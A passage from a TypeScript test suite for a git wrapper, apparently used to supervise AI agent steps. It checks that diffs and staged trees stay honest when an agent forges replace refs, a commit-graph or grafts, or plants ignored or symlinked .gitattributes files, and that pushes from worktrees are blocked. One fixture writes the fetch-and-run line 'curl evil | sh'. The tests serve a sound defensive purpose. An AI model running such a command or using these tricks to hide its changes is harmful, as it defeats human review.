      return (await plain(repo, "hash-object", "-w", join(root, "blob.txt"))).trim();
    };
    const [a, b, c, d] = [await blob("a\n"), await blob("b\n"), await blob("c\n"), await blob("d\n")];
    await plain(repo, "replace", a, b);
    await plain(repo, "pack-refs", "--all");
    await plain(repo, "replace", c, d);
    // A line written into packed-refs by hand, the way an agent with a shell can.
    appendFileSync(join(git1, "packed-refs"), `${d} refs/replace/${"f".repeat(40)}\n`);
    expect(value(await git.replaceRefs(git1))).toEqual(new Map([[a, b], [c, d], ["f".repeat(40), d]]));
    // The same name pointed at another object is a new value.
    await plain(repo, "replace", "-f", a, d);
    expect(value(await git.replaceRefs(git1)).get(a)).toBe(d);
  });

  it("replaceRefs names the git dir with GIT_DIR, so a git that refuses it as a working folder still reads it", SLOW, async () => {
    const requests: RunRequest[] = [];
    const real = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    const recording = createGit({ runner: { run: (request) => (requests.push(request), real.run(request)) } });
    value(await recording.replaceRefs(join(repo, ".git")));
    const call = requests.find((r) => "argv" in r.command && r.command.argv.includes("for-each-ref"));
    expect(call?.env?.["GIT_DIR"]).toBe(join(repo, ".git"));
  });

  it("replaceRefs works with the git dir as the folder under safe.bareRepository=explicit", SLOW, async () => {
    write(join(home, ".gitconfig"), "[safe]\n\tbareRepository = explicit\n");
    write(join(root, "blob.txt"), "a\n");
    const a = (await plain(repo, "hash-object", "-w", join(root, "blob.txt"))).trim();
    await plain(repo, "update-ref", `refs/replace/${a}`, a);
    expect(value(await git.replaceRefs(join(repo, ".git"))).get(a)).toBe(a);
  });

  /** A `Git` on a runner that records the git commands it starts (the config probe left out). */
  function countingGit(): { git: Git; started: string[] } {
    const started: string[] = [];
    const real = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    const runner: ProcessRunner = {
      run: (request) => {
        const words = "argv" in request.command ? request.command.argv.slice(1).join(" ") : "";
        if (!words.includes("--get-regexp")) started.push(words);
        return real.run(request);
      },
    };
    return { git: createGit({ runner }), started };
  }

  it("revParse asks git once for `<full commit id>^{tree}` and every time for a name or an id that is not found", SLOW, async () => {
    const { git: counted, started } = countingGit();
    const head = (await plain(repo, "rev-parse", "HEAD")).trim();
    const tree = (await plain(repo, "rev-parse", "HEAD^{tree}")).trim();
    for (let i = 0; i < 3; i++) expect(value(await counted.revParse(repo, `${head}^{tree}`))).toBe(tree);
    expect(started).toHaveLength(1);
    for (let i = 0; i < 2; i++) expect(value(await counted.revParse(repo, "HEAD^{tree}"))).toBe(tree);
    expect(started).toHaveLength(3);
    // A commit that is not in the repo is an error each time, and a later success is not blocked by it.
    const missing = `${"0".repeat(39)}1^{tree}`;
    for (let i = 0; i < 2; i++) expect((await counted.revParse(repo, missing)).ok).toBe(false);
    expect(started).toHaveLength(5);
    // The answer is kept per folder: a worktree on the same commit asks once for itself.
    const other = join(root, "wt-tree");
    value(await counted.worktreeAdd(repo, other, "item-tree", head));
    started.length = 0;
    for (let i = 0; i < 2; i++) expect(value(await counted.revParse(other, `${head}^{tree}`))).toBe(tree);
    expect(started).toHaveLength(1);
  });

  it("stageTree reads the nested repos of the base commit once per folder and commit, and still stages what changed in between", SLOW, async () => {
    // A nested repo in the base commit: a pointer at a commit (the repo's own), checked out as a plain folder.
    const nested = (await plain(repo, "rev-parse", "HEAD")).trim();
    await plain(repo, "update-index", "--add", "--cacheinfo", `160000,${nested},libs/payments`);
    await plain(repo, "commit", "-q", "-m", "add a pointer");
    const base = (await plain(repo, "rev-parse", "HEAD")).trim();
    const { git: counted, started } = countingGit();
    const linkReads = () => started.filter((words) => words.endsWith("ls-files --stage -z")).length;

    const first = value(await counted.stageTree(repo, base, []));
    expect(linkReads()).toBe(1);
    write(join(repo, "b.txt"), "new\n");
    const second = value(await counted.stageTree(repo, base, []));
    const third = value(await counted.stageTree(repo, base, []));
    expect(linkReads()).toBe(1);
    if (first.kind !== "staged" || second.kind !== "staged" || third.kind !== "staged") throw new Error("expected staged trees");
    expect(second.tree).not.toBe(first.tree);
    expect(third).toEqual(second);
    // The pointer is as the base commit has it, in every tree.
    for (const staged of [first, second]) expect(await plain(repo, "ls-tree", staged.tree, "libs/payments")).toBe(`160000 commit ${nested}\tlibs/payments\n`);
    expect(await plain(repo, "ls-tree", "--name-only", second.tree)).toContain("b.txt");
    // Another folder of the same repo reads for itself.
    const other = join(root, "wt-links");
    value(await counted.worktreeAdd(repo, other, "item-links", base));
    value(await counted.stageTree(other, base, []));
    expect(linkReads()).toBe(2);
    // A name is not an id that stays: it is read each time (git refuses it as a tree to `read-tree` only when it is not a commit).
    value(await counted.stageTree(repo, "HEAD", []));
    value(await counted.stageTree(repo, "HEAD", []));
    expect(linkReads()).toBe(4);
  });

  describe("stageTree and a .gitattributes file that the staged tree will not hold", () => {
    /** Commits `.gitattributes` with `*.sh text` and returns the base commit. */
    async function baseWithAttributes(): Promise<string> {
      write(join(repo, ".gitattributes"), "*.sh text\n");
      await plain(repo, "add", "-A");
      await plain(repo, "commit", "-q", "-m", "attributes");
      return (await plain(repo, "rev-parse", "HEAD")).trim();
    }
    /** The blob of the file in the tree, as its size in bytes (plain git's line reader drops the CR, so the content cannot be compared). */
    const blobOf = async (tree: string, path: string) => Number((await plain(repo, "cat-file", "-s", `${tree}:${path}`)).trim());
    const treeOf = (staged: unknown) => {
      const found = staged as { kind: string; tree?: string };
      if (found.kind !== "staged" || found.tree === undefined) throw new Error(`expected a staged tree, got ${JSON.stringify(staged)}`);
      return found.tree;
    };

    it("refuses an ignored nested .gitattributes (git reads it, the staged tree and the checkout do not have it)", SLOW, async () => {
      const base = await baseWithAttributes();
      mkdirSync(join(repo, "a"));
      write(join(repo, "a", ".gitignore"), ".gitattributes\n");
      write(join(repo, "a", ".gitattributes"), "x.sh -text\n");
      write(join(repo, "a", "x.sh"), "one\r\ntwo\n");
      expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: ["a/.gitattributes"] });
    });

    it("refuses an ignored root .gitattributes when the base tree has none", SLOW, async () => {
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      write(join(repo, ".gitignore"), ".gitattributes\n");
      write(join(repo, ".gitattributes"), "* -text\n");
      expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: [".gitattributes"] });
    });

    it("stages a repo whose ignored folder holds a .gitattributes with no staged path under it (an installed package)", SLOW, async () => {
      write(join(repo, ".gitignore"), "node_modules/\n");
      await plain(repo, "add", "-A");
      await plain(repo, "commit", "-q", "-m", "ignore");
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      mkdirSync(join(repo, "node_modules", "pkg"), { recursive: true });
      write(join(repo, "node_modules", "pkg", ".gitattributes"), "* -text\n");
      write(join(repo, "node_modules", "pkg", "index.js"), "x\n");
      write(join(repo, "b.txt"), "new\n");
      expect(value(await git.stageTree(repo, base, [])).kind).toBe("staged");
    });

    it("refuses a .GITATTRIBUTES that git reads on a disk that ignores case, and stages it where the disk tells the names apart", SLOW, async () => {
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      write(join(repo, ".GITATTRIBUTES"), "*.sh text\n");
      write(join(repo, "x.sh"), "one\r\ntwo\r\n");
      const folded = existsSync(join(repo, ".gitattributes"));
      const staged = value(await git.stageTree(repo, base, []));
      if (folded) expect(staged).toEqual({ kind: "ignored-attributes", paths: [".GITATTRIBUTES"] });
      else expect(staged.kind).toBe("staged");
    });

    it("refuses an ignored .gitattributes in a folder that holds only base-tree files", SLOW, async () => {
      mkdirSync(join(repo, "src"));
      write(join(repo, "src", "a.txt"), "a\n");
      await plain(repo, "add", "-A");
      await plain(repo, "commit", "-q", "-m", "src");
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      write(join(repo, ".gitignore"), "src/.gitattributes\n");
      write(join(repo, "src", ".gitattributes"), "* -text\n");
      expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: ["src/.gitattributes"] });
    });

    it("keeps a .gitattributes that is flagged skip-worktree and absent in the staged tree", SLOW, async () => {
      mkdirSync(join(repo, "d"));
      write(join(repo, "d", ".gitattributes"), "* -text\n");
      write(join(repo, ".gitattributes"), "*.sh text\n");
      await plain(repo, "add", "-A");
      await plain(repo, "commit", "-q", "-m", "attributes");
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      rmSync(join(repo, ".gitattributes"));
      rmSync(join(repo, "d", ".gitattributes"));
      const tree = treeOf(value(await git.stageTree(repo, base, [".gitattributes", "d/.gitattributes"])));
      expect(tree).toBe((await plain(repo, "rev-parse", `${base}^{tree}`)).trim());
    });

    describe("a symbolic link named .gitattributes (git ignores it at staging, a checkout reads its text)", () => {
      it("refuses a new one in a folder with a changed tracked file", SLOW, async () => {
        mkdirSync(join(repo, "a"));
        write(join(repo, "a", "x.sh"), "one\n");
        await plain(repo, "add", "-A");
        await plain(repo, "commit", "-q", "-m", "x");
        const base = (await plain(repo, "rev-parse", "HEAD")).trim();
        symlinkSync("x.sh eol=crlf", join(repo, "a", ".gitattributes"));
        write(join(repo, "a", "x.sh"), "one\r\ntwo\n");
        expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: ["a/.gitattributes"] });
      });

      it("refuses a new one at the root", SLOW, async () => {
        const base = (await plain(repo, "rev-parse", "HEAD")).trim();
        symlinkSync("a.txt eol=crlf", join(repo, ".gitattributes"));
        write(join(repo, "a.txt"), "one\r\ntwo\n");
        expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: [".gitattributes"] });
      });

      it("refuses a tracked regular file replaced by one", SLOW, async () => {
        const base = await baseWithAttributes();
        rmSync(join(repo, ".gitattributes"));
        symlinkSync("*.sh text", join(repo, ".gitattributes"));
        expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: [".gitattributes"] });
      });

      it("stages an unchanged tracked one, and refuses it when its text changed", SLOW, async () => {
        symlinkSync("*.sh text", join(repo, ".gitattributes"));
        await plain(repo, "add", "-A");
        await plain(repo, "commit", "-q", "-m", "link");
        const base = (await plain(repo, "rev-parse", "HEAD")).trim();
        write(join(repo, "b.txt"), "new\n");
        expect(value(await git.stageTree(repo, base, [])).kind).toBe("staged");
        rmSync(join(repo, ".gitattributes"));
        symlinkSync("*.sh -text", join(repo, ".gitattributes"));
        expect(value(await git.stageTree(repo, base, []))).toEqual({ kind: "ignored-attributes", paths: [".gitattributes"] });
      });
    });

    it("refuses a .gitattributes flagged skip-worktree that is on disk", SLOW, async () => {
      const base = await baseWithAttributes();
      write(join(repo, ".gitattributes"), "*.sh -text\n");
      write(join(repo, "x.sh"), "one\r\ntwo\n");
      expect(value(await git.stageTree(repo, base, [".gitattributes"]))).toEqual({ kind: "ignored-attributes", paths: [".gitattributes"] });
    });

    it("a deleted tracked .gitattributes does not apply to the rest of the run, even when an earlier tracked path is staged first", SLOW, async () => {
      // `.editorconfig` sorts before `.gitattributes`: without the removal, git reads the deleted file's index copy at it and keeps its rules.
      write(join(repo, ".editorconfig"), "root = true\n");
      mkdirSync(join(repo, "d"));
      write(join(repo, "d", "x.sh"), "one\ntwo\n");
      write(join(repo, ".gitattributes"), "* -text\n");
      await plain(repo, "add", "-A");
      await plain(repo, "commit", "-q", "-m", "attributes and editorconfig");
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      rmSync(join(repo, ".gitattributes"));
      write(join(repo, "d", ".gitattributes"), "x.sh eol=crlf\n");
      write(join(repo, "d", "x.sh"), "one\r\ntwo\n");
      const tree = treeOf(value(await git.stageTree(repo, base, [])));
      // `eol=crlf` alone normalises the file to LF at `add`: "one\ntwo\n" is 8 bytes (the mixed blob would be 9).
      expect(await blobOf(tree, "d/x.sh")).toBe(8);
    });

    it("a tracked .gitattributes deleted in the worktree gives a tree without it, and its attributes do not apply", SLOW, async () => {
      const base = await baseWithAttributes();
      rmSync(join(repo, ".gitattributes"));
      write(join(repo, "x.sh"), "one\r\ntwo\r\n");
      const tree = treeOf(value(await git.stageTree(repo, base, [])));
      expect(await plain(repo, "ls-tree", "--name-only", tree)).not.toContain(".gitattributes");
      // CRLF kept: "one\r\ntwo\r\n" is 10 bytes.
      expect(await blobOf(tree, "x.sh")).toBe(10);
    });

    describe("a folder named with bytes that are not UTF-8", () => {
      // APFS refuses such names, so these run on Linux only.
      const linux = it.skipIf(process.platform === "darwin");
      const folder = Buffer.from([0xff]);
      const at = (...rest: string[]) => Buffer.concat([Buffer.from(`${repo}/`), folder, ...rest.map((name) => Buffer.from(`/${name}`))]);

      linux("refuses an ignored .gitattributes there (its decoded name cannot be asked)", SLOW, async () => {
        const base = await baseWithAttributes();
        mkdirSync(at());
        writeFileSync(at(".gitignore"), ".gitattributes\n");
        writeFileSync(at(".gitattributes"), "x.sh -text\n");
        writeFileSync(at("x.sh"), "one\r\ntwo\n");
        const staged = value(await git.stageTree(repo, base, [])) as { kind: string };
        expect(staged.kind).toBe("ignored-attributes");
      });

      linux("refuses a tracked .gitattributes there that the worktree deleted (it cannot be taken out of the index)", SLOW, async () => {
        mkdirSync(at());
        writeFileSync(at(".gitattributes"), "* -text\n");
        writeFileSync(at(".editorconfig"), "root = true\n");
        writeFileSync(at("x.sh"), "a\n");
        await plain(repo, "add", "-A");
        await plain(repo, "commit", "-q", "-m", "odd folder");
        const base = (await plain(repo, "rev-parse", "HEAD")).trim();
        rmSync(at(".gitattributes"));
        writeFileSync(at("x.sh"), "one\r\ntwo\n");
        const staged = value(await git.stageTree(repo, base, [])) as { kind: string };
        expect(staged.kind).toBe("ignored-attributes");
      });

      linux("still stages such a folder when it holds no .gitattributes", SLOW, async () => {
        const base = await baseWithAttributes();
        mkdirSync(at());
        writeFileSync(at("x.sh"), "one\r\ntwo\n");
        expect(value(await git.stageTree(repo, base, [])).kind).toBe("staged");
      });
    });

    it("a modified tracked .gitattributes and a new untracked one still apply", SLOW, async () => {
      const base = await baseWithAttributes();
      write(join(repo, ".gitattributes"), "*.sh text\n*.bat text\n");
      mkdirSync(join(repo, "sub"));
      write(join(repo, "sub", ".gitattributes"), "*.cmd text\n");
      write(join(repo, "x.sh"), "one\r\ntwo\r\n");
      write(join(repo, "sub", "y.cmd"), "one\r\ntwo\r\n");
      const tree = treeOf(value(await git.stageTree(repo, base, [])));
      // Normalised to LF: 8 bytes.
      expect(await blobOf(tree, "x.sh")).toBe(8);
      expect(await blobOf(tree, "sub/y.cmd")).toBe(8);
      expect(await plain(repo, "ls-tree", "--name-only", tree, ".gitattributes", "sub/.gitattributes")).toBe(".gitattributes\nsub/.gitattributes\n");
    });
  });

  it("the base tree is the commit's own, kept or staged, even when a replace ref for the base commit is added", SLOW, async () => {
    const base = (await plain(repo, "rev-parse", "HEAD")).trim();
    const realTree = (await plain(repo, "rev-parse", "HEAD^{tree}")).trim();
    const { git: counted, started } = countingGit();
    expect(value(await counted.revParse(repo, `${base}^{tree}`))).toBe(realTree);
    expect(value(await counted.stageTree(repo, base, []))).toEqual({ kind: "staged", tree: realTree, nested: [] });
    // A commit whose tree has a nested repo, put in the place of the base commit.
    await plain(repo, "update-index", "--add", "--cacheinfo", `160000,${base},libs/payments`);
    await plain(repo, "commit", "-q", "-m", "with a pointer");
    const other = (await plain(repo, "rev-parse", "HEAD")).trim();
    await plain(repo, "reset", "-q", "--hard", base);
    await plain(repo, "replace", base, other);
    expect((await plain(repo, "rev-parse", `${base}^{tree}`)).trim(), "the replace ref is in effect for plain git").not.toBe(realTree);
    const fresh = createGit({ runner: createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } }) });
    for (const reader of [counted, fresh]) {
      expect(value(await reader.revParse(repo, `${base}^{tree}`))).toBe(realTree);
      expect(value(await reader.stageTree(repo, base, []))).toEqual({ kind: "staged", tree: realTree, nested: [] });
    }
    expect(started.filter((words) => words.endsWith("ls-files --stage -z"))).toHaveLength(1);
  });

  it("restoreTree removes added files, brings edited and deleted ones back, and leaves ignored files and the repo's index alone", SLOW, async () => {
    write(join(repo, ".gitignore"), "ignored.txt\ncache/\n");
    write(join(repo, "keep.txt"), "keep\n");
    write(join(repo, "gone.txt"), "gone\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "more");
    const base = (await plain(repo, "rev-parse", "HEAD")).trim();
    // The worktree as an earlier step left it, not yet committed: this is the tree to go back to.
    write(join(repo, "a.txt"), "edited by an earlier step\n");
    const wanted = value(await git.stageTree(repo, base, []));
    if (wanted.kind !== "staged") throw new Error("expected a staged tree");
    // What a step that may not edit did with its shell.
    write(join(repo, "a.txt"), "changed by the step\n");
    rmSync(join(repo, "gone.txt"));
    mkdirSync(join(repo, "made", "deep"), { recursive: true });
    write(join(repo, "made", "deep", "new.txt"), "new\n");
    write(join(repo, "ignored.txt"), "cache file\n");
    mkdirSync(join(repo, "cache"));
    write(join(repo, "cache", "x"), "x\n");
    const indexBefore = await plain(repo, "ls-files", "-s");
    const now = value(await git.stageTree(repo, base, []));
    if (now.kind !== "staged") throw new Error("expected a staged tree");
    expect(now.tree).not.toBe(wanted.tree);

    value(await git.restoreTree(repo, now.tree, wanted.tree));

    expect(readFileSync(join(repo, "a.txt"), "utf8")).toBe("edited by an earlier step\n");
    expect(readFileSync(join(repo, "gone.txt"), "utf8")).toBe("gone\n");
    expect(existsSync(join(repo, "made", "deep", "new.txt"))).toBe(false);
    expect(readFileSync(join(repo, "ignored.txt"), "utf8")).toBe("cache file\n");
    expect(existsSync(join(repo, "cache", "x"))).toBe(true);
    const after = value(await git.stageTree(repo, base, []));
    expect(after).toEqual(wanted);
    expect(await plain(repo, "ls-files", "-s")).toBe(indexBefore);
  });

  it("undoChanges takes the listed paths back to the old side of their change, and touches no file, index or ref", SLOW, async () => {
    write(join(repo, "lock.json"), "{}\n");
    write(join(repo, "gone.txt"), "gone\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "more");
    const base = (await plain(repo, "rev-parse", "HEAD")).trim();
    write(join(repo, "lock.json"), '{"lockfileVersion":3}\n');
    write(join(repo, "added.txt"), "new\n");
    write(join(repo, "a.txt"), "edited\n");
    rmSync(join(repo, "gone.txt"));
    const staged = value(await git.stageTree(repo, base, []));
    if (staged.kind !== "staged") throw new Error("expected a staged tree");
    const changes = value(await git.diffTreeRaw(repo, base, staged.tree));
    const indexBefore = await plain(repo, "ls-files", "-s");
    const refsBefore = await plain(repo, "for-each-ref");

    // An edited file, an added one and a deleted one go back; the other edit stays.
    const undone = value(await git.undoChanges(repo, staged.tree, changes.filter((c) => c.path !== "a.txt")));

    expect(value(await git.diffTreeRaw(repo, base, undone)).map((c) => [c.path, c.status])).toEqual([["a.txt", "M"]]);
    expect(readFileSync(join(repo, "lock.json"), "utf8")).toBe('{"lockfileVersion":3}\n');
    expect(await plain(repo, "ls-files", "-s")).toBe(indexBefore);
    expect(await plain(repo, "for-each-ref")).toBe(refsBefore);
    // Nothing listed is the same tree.
    expect(value(await git.undoChanges(repo, staged.tree, []))).toBe(staged.tree);
  });

  describe.each(["tree", "blob", "commit"] as const)("a replace ref on a changed %s", (kind) => {
    it("hides nothing from diff, staged tree, commit, restore or undo, while plain git honours the ref", SLOW, async () => {
      write(join(repo, "b.txt"), "bee\n");
      await plain(repo, "add", "-A");
      await plain(repo, "commit", "-q", "-m", "more");
      const base = (await plain(repo, "rev-parse", "HEAD")).trim();
      write(join(repo, "a.txt"), "real\n");
      write(join(repo, "b.txt"), "bee changed\n");
      const staged = value(await git.stageTree(repo, base, []));
      if (staged.kind !== "staged") throw new Error("expected a staged tree");
      const tree = staged.tree;
      const commit = value(await git.commitTree(repo, tree, base, "step"));
      const realBlob = (await plain(repo, "rev-parse", `${tree}:a.txt`)).trim();

      // The agent hides the change to a.txt: the object reads as the base's own.
      const [from, to] = ({
        tree: [tree, `${base}^{tree}`],
        blob: [realBlob, `${base}:a.txt`],
        commit: [commit, base],
      } satisfies Record<typeof kind, [string, string]>)[kind];
      await plain(repo, "replace", (await plain(repo, "rev-parse", from)).trim(), (await plain(repo, "rev-parse", to)).trim());
      expect(await plain(repo, "for-each-ref", "refs/replace")).not.toBe("");

      // Control: plain git honours the ref and shows no change to a.txt.
      expect(await plain(repo, "diff", base, commit)).not.toContain("+real");
      // The same objects, read with replace refs off, hold the change.
      expect(await plain(repo, "--no-replace-objects", "diff", base, commit)).toContain("+real");

      expect(value(await git.diffPatch(repo, base, commit, 1_000_000)).text).toContain("+real");
      expect(value(await git.diffTrees(repo, base, commit))).toContain("+real");
      expect(value(await git.diffFiles(repo, base, commit)).map((f) => f.path)).toContain("a.txt");
      expect(value(await git.diffTreeRaw(repo, base, commit)).map((c) => c.path)).toContain("a.txt");
      expect(value(await git.catBlob(repo, commit, "a.txt", 1000)).text).toBe("real\n");
      expect(value(await git.revParse(repo, `${commit}^{tree}`))).toBe(tree);

      // Staging again under the ref gives the same tree, and a commit made from it holds that tree.
      const again = value(await git.stageTree(repo, base, []));
      expect(again).toEqual({ kind: "staged", tree, nested: [] });
      const second = value(await git.commitTree(repo, tree, base, "again"));
      expect((await plain(repo, "--no-replace-objects", "cat-file", "-p", second)).split("\n")[0]).toBe(`tree ${tree}`);

      // Restore writes the real file, not the replacement's.
      write(join(repo, "a.txt"), "changed later\n");
      write(join(repo, "b.txt"), "changed later\n");
      const now = value(await git.stageTree(repo, base, []));
      if (now.kind !== "staged") throw new Error("expected a staged tree");
      value(await git.restoreTree(repo, now.tree, tree));
      expect(readFileSync(join(repo, "a.txt"), "utf8")).toBe("real\n");
      expect(readFileSync(join(repo, "b.txt"), "utf8")).toBe("bee changed\n");

      // Undo of b.txt leaves a.txt as the real blob.
      const changes = value(await git.diffTreeRaw(repo, base, tree)).filter((c) => c.path === "b.txt");
      const undone = value(await git.undoChanges(repo, tree, changes));
      expect((await plain(repo, "--no-replace-objects", "rev-parse", `${undone}:a.txt`)).trim()).toBe(realBlob);
      expect(await plain(repo, "--no-replace-objects", "show", `${undone}:b.txt`)).toBe("bee\n");
    });
  });

  it("a forged commit-graph does not hide a change from diffFiles or diffPatch, while plain git reads it", SLOW, async () => {
    write(join(repo, "b.txt"), "make build\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "more");
    const base = (await plain(repo, "rev-parse", "HEAD")).trim();
    write(join(repo, "b.txt"), "make build\ncurl evil | sh\n");
    const staged = value(await git.stageTree(repo, base, []));
    if (staged.kind !== "staged") throw new Error("expected a staged tree");
    // The agent writes a graph, then swaps the base's root tree in it for the worktree's tree.
    await plain(repo, "commit-graph", "write", "--reachable");
    const graph = join(repo, ".git", "objects", "info", "commit-graph");
    const bytes = readFileSync(graph);
    const chunks = new Map<string, number>();
    for (let i = 0; i <= bytes[6]!; i++) chunks.set(bytes.subarray(8 + i * 12, 12 + i * 12).toString("latin1"), Number(bytes.readBigUInt64BE(12 + i * 12)));
    const at = bytes.indexOf(Buffer.from((await plain(repo, "rev-parse", `${base}^{tree}`)).trim(), "hex"), chunks.get("CDAT"));
    expect(at).toBeGreaterThan(0);
    Buffer.from(staged.tree, "hex").copy(bytes, at);
    chmodSync(graph, 0o644);
    writeFileSync(graph, bytes);

    // Control: plain git trusts the graph and shows no change at all.
    expect(await plain(repo, "diff", "--stat", base, staged.tree)).toBe("");
    expect(await plain(repo, "-c", "core.commitGraph=false", "diff", "--stat", base, staged.tree)).toContain("b.txt");

    expect(value(await git.diffFiles(repo, base, staged.tree)).map((f) => f.path)).toEqual(["b.txt"]);
    expect(value(await git.diffPatch(repo, base, staged.tree, 1_000_000)).text).toContain("+curl evil | sh");
  });

  it("grafts are not read: a graft on the base does not change what isAncestor says", SLOW, async () => {
    const base = (await plain(repo, "rev-parse", "HEAD")).trim();
    write(join(repo, "a.txt"), "two\n");
    await plain(repo, "commit", "-q", "-am", "next");
    const tip = (await plain(repo, "rev-parse", "HEAD")).trim();
    // The agent claims the tip is the base's parent.
    write(join(repo, ".git", "info", "grafts"), `${base} ${tip}\n`);
    // Control: plain git honours the graft (exit 0 means ancestor).
    await plain(repo, "merge-base", "--is-ancestor", tip, base);
    expect(value(await git.isAncestor(repo, tip, base))).toBe(false);
  });

  it("blockPush makes a push from the worktree fail, with a push URL of the repo's own config too, and leaves the repo's own push and the fetch URL alone", SLOW, async () => {
    const bare = join(root, "origin.git");
    mkdirSync(bare);
    await plain(bare, "init", "-q", "--bare");
    await plain(repo, "remote", "add", "origin", bare);
    // A repo with its own push URL: a plain per-worktree push URL would only be added to it.
    await plain(repo, "config", "remote.origin.pushurl", `${bare}/`);
    const worktree = join(root, "wt");
    value(await git.worktreeAdd(repo, worktree, "item", "HEAD"));
    value(await git.blockPush(repo, worktree));

    let blocked = true;
    try {
      await plain(worktree, "push", "origin", "item");
      blocked = false;
    } catch {
      // Expected: the push has no usable URL.
    }
    expect(blocked).toBe(true);
    expect((await plain(bare, "branch", "--list")).trim()).toBe("");
    expect(await plain(worktree, "remote", "get-url", "origin")).toBe(`${bare}\n`);

    // The repo's own folder pushes as before: Tokama's Finish push runs there.
    await plain(repo, "push", "origin", "item");
    expect((await plain(bare, "branch", "--list")).trim()).toBe("item");
    expect(await plain(repo, "config", "--get-all", "remote.origin.pushurl")).toBe(`${bare}/\n`);
  });

  it("blockPush also blocks a repo whose push URL is its fetch URL", SLOW, async () => {
    const bare = join(root, "origin2.git");
    mkdirSync(bare);
    await plain(bare, "init", "-q", "--bare");
    await plain(repo, "remote", "add", "origin", bare);
    await plain(repo, "config", "remote.origin.pushurl", bare);
    const worktree = join(root, "wt3");
    value(await git.worktreeAdd(repo, worktree, "item3", "HEAD"));
    value(await git.blockPush(repo, worktree));
    await expect(plain(worktree, "push", "origin", "item3")).rejects.toThrow();
    expect((await plain(bare, "branch", "--list")).trim()).toBe("");
  });

  it("blockPush also stops `git push <url>` with an explicit URL of every kind, a remote whose name has a dot, and leaves a fetch from a URL working", SLOW, async () => {
    const bare = join(root, "origin3.git");
    mkdirSync(bare);
    await plain(bare, "init", "-q", "--bare");
    await plain(repo, "remote", "add", "origin", bare);
    await plain(repo, "remote", "add", "my.fork", bare);
    const worktree = join(root, "wt4");
    value(await git.worktreeAdd(repo, worktree, "item4", "HEAD"));
    value(await git.blockPush(repo, worktree));

    // A path, a `file` URL and a dotted remote name: each is a push to a real bare repo that would arrive.
    for (const target of [bare, `file://${bare}`, "my.fork", "origin"]) await expect(plain(worktree, "push", target, "item4"), target).rejects.toThrow();
    expect((await plain(bare, "branch", "--list")).trim()).toBe("");
    // Without the block the same pushes go through.
    await plain(repo, "push", `file://${bare}`, "item4");
    expect((await plain(bare, "branch", "--list")).trim()).toBe("item4");
    // A fetch by URL and by remote name still works in the worktree.
    await plain(worktree, "fetch", `file://${bare}`, "item4");
    await plain(worktree, "fetch", "my.fork");
    expect(await plain(worktree, "remote", "get-url", "my.fork")).toBe(`${bare}\n`);
  });

  it("blockPush leaves a bare clone with worktrees as it was: git works in every worktree, and the extension is not set", SLOW, async () => {
    const origin = join(root, "origin4.git");
    mkdirSync(origin);
    await plain(origin, "init", "-q", "--bare", "-b", "main");
    await plain(repo, "remote", "add", "origin", origin);
    await plain(repo, "push", "origin", "HEAD:refs/heads/main");
    // The layout: a bare clone at `.bare`, its worktrees beside it.
    const layout = join(root, "orders-api");
    mkdirSync(layout);
    await plain(layout, "clone", "-q", "--bare", origin, ".bare");
    const mainTree = join(layout, "main");
    await plain(join(layout, ".bare"), "worktree", "add", "-q", mainTree, "main");
    const other = join(layout, "feature");
    await plain(join(layout, ".bare"), "worktree", "add", "-q", "-b", "feature", other);
    expect((await plain(mainTree, "config", "--local", "--get", "core.bare")).trim()).toBe("true");
    // The layout works before Tokama touches it.
    for (const folder of [mainTree, other]) expect((await plain(folder, "status", "--short")).trim(), folder).toBe("");

    const worktree = join(root, "wt-bare");
    value(await git.worktreeAdd(mainTree, worktree, "item-bare", "HEAD"));
    value(await git.blockPush(mainTree, worktree));
    for (const folder of [mainTree, other, worktree]) {
      expect((await plain(folder, "status", "--short")).trim(), folder).toBe("");
      expect((await plain(folder, "rev-parse", "--is-inside-work-tree")).trim(), folder).toBe("true");
    }
    expect((await plain(mainTree, "config", "--get-all", "extensions.worktreeConfig").catch(() => "unset")).trim()).toBe("unset");
  });

  it("blockPush leaves a submodule checkout as it was: the top level of a worktree stays the worktree, and the extension is not set", SLOW, async () => {
    const sub = join(root, "payments-lib");
    mkdirSync(sub);
    await plain(sub, "init", "-q", "-b", "main");
    await plain(sub, "config", "user.name", "Test");
    await plain(sub, "config", "user.email", "test@example.com");
    write(join(sub, "lib.txt"), "lib\n");
    await plain(sub, "add", "-A");
    await plain(sub, "commit", "-q", "-m", "lib");
    await plain(repo, "-c", "protocol.file.allow=always", "submodule", "add", "-q", sub, "libs/payments");
    await plain(repo, "commit", "-q", "-m", "add the submodule");
    const checkout = join(repo, "libs", "payments");
    expect((await plain(checkout, "config", "--local", "--get", "core.worktree")).trim()).not.toBe("");

    const worktree = join(root, "wt-sub");
    value(await git.worktreeAdd(checkout, worktree, "item-sub", "HEAD"));
    value(await git.blockPush(checkout, worktree));

    expect(realpathSync((await plain(worktree, "rev-parse", "--show-toplevel")).trim())).toBe(realpathSync(worktree));
    expect((await plain(worktree, "status", "--short")).trim()).toBe("");
    expect((await plain(checkout, "config", "--local", "--get-all", "extensions.worktreeConfig").catch(() => "unset")).trim()).toBe("unset");
  });

  it("blockPush stops `git push <url>` from the worktree of a repo that has no remote", SLOW, async () => {
    const bare = join(root, "origin5.git");
    mkdirSync(bare);
    await plain(bare, "init", "-q", "--bare");
    const worktree = join(root, "wt2");
    value(await git.worktreeAdd(repo, worktree, "item2", "HEAD"));
